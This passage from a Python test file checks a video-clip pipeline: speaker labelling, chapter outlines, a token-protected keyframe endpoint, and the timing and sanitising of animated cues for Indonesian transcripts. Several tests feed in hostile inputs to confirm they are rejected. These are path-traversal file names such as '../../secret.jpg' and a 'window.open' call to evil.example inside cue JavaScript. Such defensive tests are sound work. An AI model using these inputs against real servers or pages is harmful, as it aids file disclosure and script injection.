        {"start": 4.2, "end": 8.0, "text": "Apa yang terjadi dengan IHSG?"},
        {"start": 8.1, "end": 12.0, "text": "IHSG turun sebelas persen."},
    ]

    def test_labels_flip_on_a_question_and_stay_deterministic(self):
        labels = agent_hook._assign_speaker_labels(self.SEGMENTS)
        self.assertEqual(labels, ["SPEAKER_0", "SPEAKER_1", "SPEAKER_1"])
        self.assertEqual(labels, agent_hook._assign_speaker_labels(self.SEGMENTS))
        self.assertEqual(agent_hook._count_speaker_turns(labels), 1)

    def test_an_explicit_diarization_label_wins(self):
        segments = [dict(seg) for seg in self.SEGMENTS]
        segments[1]["speaker"] = "HOST"
        labels = agent_hook._assign_speaker_labels(segments)
        self.assertEqual(labels[1], "HOST")

    def test_labels_survive_the_payload(self):
        with tempfile.TemporaryDirectory() as tmp:
            payload = TranscriptContextEnrichmentTests._publish(
                tmp, {"segments": self.SEGMENTS}, 60.0
            )
        self.assertEqual(
            [segment["speaker"] for segment in payload["segments"]],
            ["SPEAKER_0", "SPEAKER_1", "SPEAKER_1"],
        )
        self.assertEqual(payload["speaker_turns"], 1)


class ChapterOutlineTests(unittest.TestCase):
    """A chapter map only for videos longer than an hour."""

    SEGMENTS = [
        {"start": 0.0, "end": 30.0, "text": "Pembuka"},
        {"start": 800.0, "end": 830.0, "text": "Bagian tengah"},
    ]

    def test_no_outline_for_a_short_video(self):
        self.assertEqual(agent_hook._build_chapter_outline(self.SEGMENTS, 1200.0, {}), [])

    def test_coarse_blocks_for_a_long_video(self):
        outline = agent_hook._build_chapter_outline(self.SEGMENTS, 4000.0, {})
        self.assertEqual(len(outline), 2)
        self.assertEqual(outline[0]["start"], 0.0)
        self.assertEqual(outline[0]["end"], agent_hook.CHAPTER_BLOCK_SECONDS)
        self.assertIn("Pembuka", outline[0]["summary"])
        self.assertIn("Bagian tengah", outline[1]["summary"])

    def test_yt_dlp_chapters_win_over_coarse_blocks(self):
        meta = {"chapters": [{"start": 0.0, "end": 200.5, "title": "Opening & Isu MSCI"}]}
        outline = agent_hook._build_chapter_outline(self.SEGMENTS, 4000.0, meta)
        self.assertEqual(len(outline), 1)
        self.assertEqual(outline[0]["summary"], "Opening & Isu MSCI")


class KeyframeEndpointTests(unittest.TestCase):
    """GET /api/agent-hook/keyframe/{job_id}/{filename} refuses to leave the job."""

    @staticmethod
    def _router():
        from routers import agent_hook as agent_hook_router
        return agent_hook_router

    def test_path_traversal_and_extension_are_rejected(self):
        from fastapi import HTTPException

        router_module = self._router()
        with tempfile.TemporaryDirectory() as tmp:
            os.makedirs(os.path.join(tmp, "keyframes"), exist_ok=True)
            for bad in ("../../secret.jpg", "..%2Fsecret.jpg", "sub/frame.jpg",
                        "frame_10pct.png", "..", ""):
                with self.assertRaises(HTTPException) as ctx:
                    router_module._resolve_keyframe_path(tmp, bad)
                self.assertEqual(ctx.exception.status_code, 400, bad)

    def test_a_missing_keyframe_is_a_404(self):
        from fastapi import HTTPException

        router_module = self._router()
        with tempfile.TemporaryDirectory() as tmp:
            os.makedirs(os.path.join(tmp, "keyframes"), exist_ok=True)
            with self.assertRaises(HTTPException) as ctx:
                router_module._resolve_keyframe_path(tmp, "frame_10pct.jpg")
        self.assertEqual(ctx.exception.status_code, 404)

    def test_a_real_keyframe_resolves_inside_the_job_folder(self):
        router_module = self._router()
        with tempfile.TemporaryDirectory() as tmp:
            keyframe_dir = os.path.join(tmp, "keyframes")
            os.makedirs(keyframe_dir, exist_ok=True)
            target = os.path.join(keyframe_dir, "frame_10pct.jpg")
            with open(target, "wb") as handle:
                handle.write(b"\xff\xd8\xff")
            resolved = router_module._resolve_keyframe_path(tmp, "frame_10pct.jpg")
        self.assertEqual(resolved, os.path.realpath(target))

    def test_endpoint_is_token_protected_and_blocks_traversal(self):
        import asyncio

        try:
            import httpx
            from fastapi import FastAPI

            router_module = self._router()
        except Exception as exc:  # pragma: no cover - optional dependency
            self.skipTest(f"fastapi/httpx unavailable: {exc}")

        app = FastAPI()
        app.include_router(router_module.router)

        def _get(path, headers):
            async def _run():
                transport = httpx.ASGITransport(app=app)
                async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as client:
                    return await client.get(path, headers=headers)

            return asyncio.run(_run())

        with tempfile.TemporaryDirectory() as tmp:
            keyframe_dir = os.path.join(tmp, "job_1", "keyframes")
            os.makedirs(keyframe_dir, exist_ok=True)
            with open(os.path.join(keyframe_dir, "frame_10pct.jpg"), "wb") as handle:
                handle.write(b"\xff\xd8\xff")

            with patch.dict(os.environ, {"OUTPUT_DIR": tmp, "AGENT_HOOK_TOKEN": "tok"}):
                anonymous = _get("/api/agent-hook/keyframe/job_1/frame_10pct.jpg", {})
                served = _get(
                    "/api/agent-hook/keyframe/job_1/frame_10pct.jpg",
                    {"X-Agent-Hook-Token": "tok"},
                )
                traversal = _get(
                    "/api/agent-hook/keyframe/job_1/..%2F..%2Fsecret.jpg",
                    {"X-Agent-Hook-Token": "tok"},
                )

        self.assertEqual(anonymous.status_code, 401)
        self.assertEqual(served.status_code, 200)
        self.assertEqual(served.content, b"\xff\xd8\xff")
        self.assertIn(traversal.status_code, (400, 404))


class Opt18AuditRegressionTests(unittest.TestCase):
    def test_combo_behind_head_and_overlay_card_survive_simultaneously_even_with_illustration_only(self):
        env = {
            "MOTION_ENABLE_BEHIND_HEAD": "1",
            "MOTION_ILLUSTRATION_ONLY": "1",
        }
        with patch.dict(os.environ, env):
            cues = agent_hook.sanitize_motion_cues([
                {
                    "id": "bh_1",
                    "template": "kinetic_punch",
                    "mode": "behind_head",
                    "start_offset": 0.8,
                    "duration": 3.0,
                    "data": {"headline": "IHSG -11%"},
                },
                {
                    "id": "sp_1",
                    "template": "custom_html",
                    "mode": "overlay_card",
                    "start_offset": 1.8,
                    "duration": 3.0,
                    "style": "ink_motion",
                    "data": {"html": "<svg><circle cx='10' cy='10' r='5'/></svg>"},
                },
            ], 30.0)
        self.assertEqual([c["id"] for c in cues], ["bh_1", "sp_1"])
        self.assertEqual([c["mode"] for c in cues], ["behind_head", "overlay_card"])

    def test_indonesian_morphology_and_abbreviated_units_prevent_false_reanchor(self):
        clip_start, clip_end = 564.30, 641.10
        rel_words = [
            ("if", 15.96), ("its", 16.10), ("too", 16.20), ("good", 16.35),
            ("to", 16.50), ("be", 16.65), ("true", 16.80), ("hati-hati", 17.40),
            ("kesiapan", 42.66), ("modalnya", 43.10), ("berapa", 43.55), ("disiplin", 44.50),
            ("return", 46.86), ("investasi", 47.30), ("asah", 48.10), ("skillnya", 48.55),
            ("kalau", 61.50), ("modalnya", 62.14), ("10", 62.60), ("juta", 62.95),
            ("dapat", 63.40), ("20", 63.80), ("sampai", 64.10), ("30", 64.45),
            ("persen", 64.80), ("bandingkan", 66.00), ("1", 66.50), ("miliar", 66.90),
        ]
        transcript = {
            "segments": [{
                "start": clip_start,
                "end": clip_end,
                "text": " ".join(w for w, _ in rel_words),
                "w": [[w, round(clip_start + rel, 2)] for w, rel in rel_words],
            }]
        }
        cues = [
            {
                "id": "cue_1",
                "template": "custom_html",
                "mode": "cutaway",
                "start_offset": 13.0,
                "duration": 4.2,
                "style": "ink_motion",
                "anchor_phrase": "too good to be true",
                "data": {"html": "<h1>TOO GOOD TO BE TRUE</h1><text>HATI-HATI!</text>"},
            },
            {
                "id": "cue_2",
                "template": "custom_html",
                "mode": "overlay_card",
                "start_offset": 36.0,
                "duration": 3.8,
                "style": "clay_motion",
                "anchor_phrase": "Kesiapan modalnya berapa",
                "data": {"html": "<h2>3 Faktor Penentu</h2><div>Kesiapan Modal</div><div>Disiplin</div>"},
            },
            {
                "id": "cue_3",
                "template": "custom_html",
                "mode": "cutaway",
                "start_offset": 56.0,
                "duration": 4.2,
                "style": "origami",
                "anchor_phrase": "modalnya 10 juta",
                "data": {
                    "html": (
                        '<div class="sc-kicker">RETURN SAMA 20-30%</div>'
                        "<h1>MODAL MENENTUKAN HASIL</h1>"
                        "<svg><text>MODAL 10 JT</text><text>MODAL 1 M</text>"
                        "<text>200-300 JT</text><text>BESARKAN MODAL + ASAH SKILL</text></svg>"
                    )
                },
            },
        ]
        buf = io.StringIO()
        with redirect_stdout(buf):
            snapped = agent_hook.snap_motion_cues_to_transcript(cues, transcript, clip_start, clip_end)
        log_out = buf.getvalue()
        self.assertEqual([c["id"] for c in snapped], ["cue_1", "cue_2", "cue_3"])
        self.assertAlmostEqual(snapped[1]["start_offset"], 42.46, places=2)
        self.assertAlmostEqual(snapped[2]["start_offset"], 61.94, places=2)
        self.assertNotIn("Dropped", log_out)
        self.assertNotIn("mismatched visual", log_out)

    def test_spoken_number_compounds_and_stem_equivalent_anchors_match(self):
        clip_start, clip_end = 0.0, 60.0
        rel_words = [
            ("pembuka", 5.0),
            ("modalnya", 18.0), ("sepuluh", 18.4), ("juta", 18.8),
            ("untung", 19.3), ("dua", 19.7), ("puluh", 20.0), ("lima", 20.3), ("persen", 20.7),
            ("atau", 21.2), ("dua", 21.5), ("ratus", 21.9), ("ribu", 22.3),
        ]
        transcript = {
            "segments": [{
                "start": clip_start,
                "end": clip_end,
                "text": " ".join(w for w, _ in rel_words),
                "words": [{"word": w, "start": rel, "end": rel + 0.25} for w, rel in rel_words],
            }]
        }
        cues = [{
            "id": "cue_num",
            "template": "custom_html",
            "mode": "cutaway",
            "start_offset": 15.0,
            "duration": 4.0,
            "anchor_phrase": "modal 10 jt",
            "data": {"html": "<h1>MODAL 10 JT</h1><text>25% / 200 RB</text>"},
        }]
        snapped = agent_hook.snap_motion_cues_to_transcript(cues, transcript, clip_start, clip_end)
        self.assertEqual(len(snapped), 1)
        self.assertAlmostEqual(snapped[0]["start_offset"], 17.80, places=2)

    def test_elastic_tail_trim_and_nudge_prevent_overlap_drop_on_close_cues(self):
        clip_start, clip_end = 0.0, 75.0
        rel_words = [
            ("penghasilan", 1.08), ("pas", 1.50),
            ("empat", 20.0), ("juta", 20.4), ("sebulan", 20.8),
            ("empat", 25.5), ("ratus", 25.9), ("ribu", 26.3), ("setahun", 26.7),
            ("langkah", 40.0), ("awal", 40.4),
            ("langkah", 45.2), ("lanjut", 45.6),
        ]
        transcript = {
            "segments": [{
                "start": clip_start,
                "end": clip_end,
                "text": " ".join(w for w, _ in rel_words),
                "words": [{"word": w, "start": rel, "end": rel + 0.25} for w, rel in rel_words],
            }]
        }
        cues = [
            {
                "id": "bh_early",
                "template": "kinetic_punch",
                "mode": "behind_head",
                "start_offset": 1.0,
                "duration": 3.0,
                "anchor_phrase": "penghasilan pas",
                "data": {"headline": "PENGHASILAN PAS"},
            },
            {
                "id": "cue_prev",
                "template": "custom_html",
                "mode": "overlay_card",
                "start_offset": 19.0,
                "duration": 3.0,
                "anchor_phrase": "empat juta sebulan",
                "data": {"html": "<div>4 JT / BLN</div>"},
            },
            {
                "id": "cue_next_cut",
                "template": "custom_html",
                "mode": "cutaway",
                "start_offset": 26.0,
                "duration": 4.0,
                "anchor_phrase": "empat ratus ribu setahun",
                "data": {"html": "<div>400 RB / THN</div>"},
            },
            {
                "id": "cue_fast_a",
                "template": "custom_html",
                "mode": "cutaway",
                "start_offset": 39.0,
                "duration": 3.8,
                "anchor_phrase": "langkah awal",
                "data": {"html": "<div>LANGKAH AWAL</div>"},
            },
            {
                "id": "cue_fast_b",
                "template": "custom_html",
                "mode": "cutaway",
                "start_offset": 46.5,
                "duration": 3.5,
                "anchor_phrase": "langkah lanjut",
                "data": {"html": "<div>LANGKAH LANJUT</div>"},
            },
        ]
        with patch.dict(os.environ, {"MOTION_ENABLE_BEHIND_HEAD": "1"}):
            snapped = agent_hook.snap_motion_cues_to_transcript(cues, transcript, clip_start, clip_end)
        self.assertEqual(len(snapped), 5)
        # behind_head keeps < 3.5s offset (0.88s >= 0.5s mode min)
        self.assertAlmostEqual(snapped[0]["start_offset"], 0.88, places=2)
        # cue_prev (19.8s, dur 3.0 -> trimmed 0.5s to 2.5s) lets cue_next_cut stay on exact 25.30s!
        self.assertAlmostEqual(snapped[1]["duration"], 2.50, places=2)
        self.assertAlmostEqual(snapped[2]["start_offset"], 25.30, places=2)
        # cue_fast_a (39.8s, trimmed 3.8 -> 3.0s) + cue_fast_b nudged to 45.8s so both survive
        self.assertGreaterEqual(
            snapped[4]["start_offset"],
            snapped[3]["start_offset"] + snapped[3]["duration"] + agent_hook.MOTION_CUE_MIN_GAP - 1e-3,
        )

    def test_window_opener_onseek_allowed_while_window_open_rejected(self):
        good = agent_hook.sanitize_motion_cues([
            _cue(
                id="ok_3d",
                template="custom_html",
                data={
                    "html": "<canvas id='c'></canvas>",
                    "js": "window.OPENER.onSeek(function(t){ tl.seek(t); });",
                },
            )
        ])
        self.assertEqual([c["id"] for c in good], ["ok_3d"])

        for bad_js in ("window.open('https://evil.example')", "window . open ('/popup')"):
            rejected = agent_hook.sanitize_motion_cues([
                _cue(id="popup", template="custom_html", data={"js": bad_js})
            ])
            self.assertEqual(rejected, [], bad_js)

    def test_opt19_story_beats_expand_duration_dynamically_and_warn_dead_air(self):
        clip_start, clip_end = 564.30, 641.10
        rel_words = [
            ("if", 12.52), ("its", 13.04), ("too", 13.40), ("good", 13.88),
            ("to", 13.98), ("be", 14.12), ("true", 14.24),
            ("then", 14.72), ("it", 14.74), ("might", 15.60), ("be", 15.76),
            ("too", 15.96), ("good", 16.24), ("to", 16.30), ("be", 16.42), ("true", 16.58),
            ("jadi", 16.80), ("jangan", 17.48), ("sampai", 17.90), ("misalkan", 18.30),
            ("dalam", 18.74), ("waktu", 19.26), ("setahun", 19.54),
            ("kita", 20.16), ("bisa", 20.54), ("punya", 20.84),
            ("sport", 22.28), ("car", 22.94), ("gitu", 25.16),
        ]
        transcript = {
            "segments": [{
                "start": clip_start,
                "end": clip_end,
                "text": " ".join(w for w, _ in rel_words),
                "w": [[w, round(clip_start + rel, 2)] for w, rel in rel_words],
            }]
        }
        dense_cue = {
            "id": "story_dense",
            "template": "custom_html",
            "mode": "cutaway",
            "start_offset": 13.0,
            "duration": 4.2,
            "style": "ink_motion",
            "anchor_phrase": "too good to be true",
            "end_anchor_phrase": "punya sport car",
            "beats": [
                {"id": "b1_hook", "anchor_phrase": "too good to be true", "sfx": "ink_scratch", "kind": "beat"},
                {"id": "b1b_warn", "anchor_phrase": "then it might be", "sfx": "ui_click", "kind": "micro"},
                {"id": "b1c_bridge", "anchor_phrase": "jangan sampai misalkan", "sfx": "ui_click", "kind": "micro"},
                {"id": "b2_year", "anchor_phrase": "dalam waktu setahun", "sfx": "paper_fold", "kind": "beat"},
                {"id": "b2b_lead", "anchor_phrase": "kita bisa punya", "sfx": "ui_click", "kind": "micro"},
                {"id": "b3_car", "anchor_phrase": "sport car", "sfx": "whoosh", "kind": "beat"},
            ],
            "data": {"html": "<h1>TOO GOOD TO BE TRUE</h1><svg><text>1 THN SPORT CAR</text></svg>"},
        }
        buf_dense = io.StringIO()
        with redirect_stdout(buf_dense):
            snapped = agent_hook.snap_motion_cues_to_transcript([dense_cue], transcript, clip_start, clip_end)
        self.assertEqual(len(snapped), 1)
        # Duration dynamically expands past 5.5s to cover the spoken phrase until after 'sport car' (22.94s)
        self.assertGreater(snapped[0]["duration"], 9.5)
        self.assertLessEqual(snapped[0]["duration"], agent_hook.MOTION_CUE_STORY_MAX_DURATION)
        beats = {b["id"]: b["offset_sec"] for b in snapped[0]["beats"]}
        self.assertLess(beats["b1_hook"], beats["b1b_warn"])
        self.assertLess(beats["b1b_warn"], beats["b2_year"])
        self.assertLess(beats["b2_year"], beats["b3_car"])
        self.assertNotIn("visual hold", buf_dense.getvalue())

        # Sparse cue with a 5.3s dead-air gap triggers [motion-beats] cadence warning
        sparse_cue = dict(dense_cue, id="story_sparse", beats=[
            {"id": "b1_hook", "anchor_phrase": "too good to be true", "sfx": "ink_scratch"},
            {"id": "b2_year", "anchor_phrase": "dalam waktu setahun", "sfx": "paper_fold"},
            {"id": "b3_car", "anchor_phrase": "sport car", "sfx": "whoosh"},
        ])
        buf_sparse = io.StringIO()
        with redirect_stdout(buf_sparse):
            sparse_out = agent_hook.snap_motion_cues_to_transcript([sparse_cue], transcript, clip_start, clip_end)
        self.assertEqual(len(sparse_out), 1)
        self.assertIn("[motion-beats]", buf_sparse.getvalue())
        self.assertIn("visual hold", buf_sparse.getvalue())

    def test_opt19_prompt_and_watcher_reference_story_beat_instinct(self):
        from hooks import watch_hook
        from services import marketing_campaign

        self.assertIn("end_anchor_phrase", marketing_campaign.MOTION_CUE_PROMPT)
        self.assertIn("beatAt", marketing_campaign.MOTION_CUE_PROMPT)
        self.assertIn(
            ".agents/instincts/motion-story-beats-and-object-illustration.md",
            watch_hook.ILLUSTRATION_SKILL_REFS,
        )


if __name__ == "__main__":
    unittest.main()
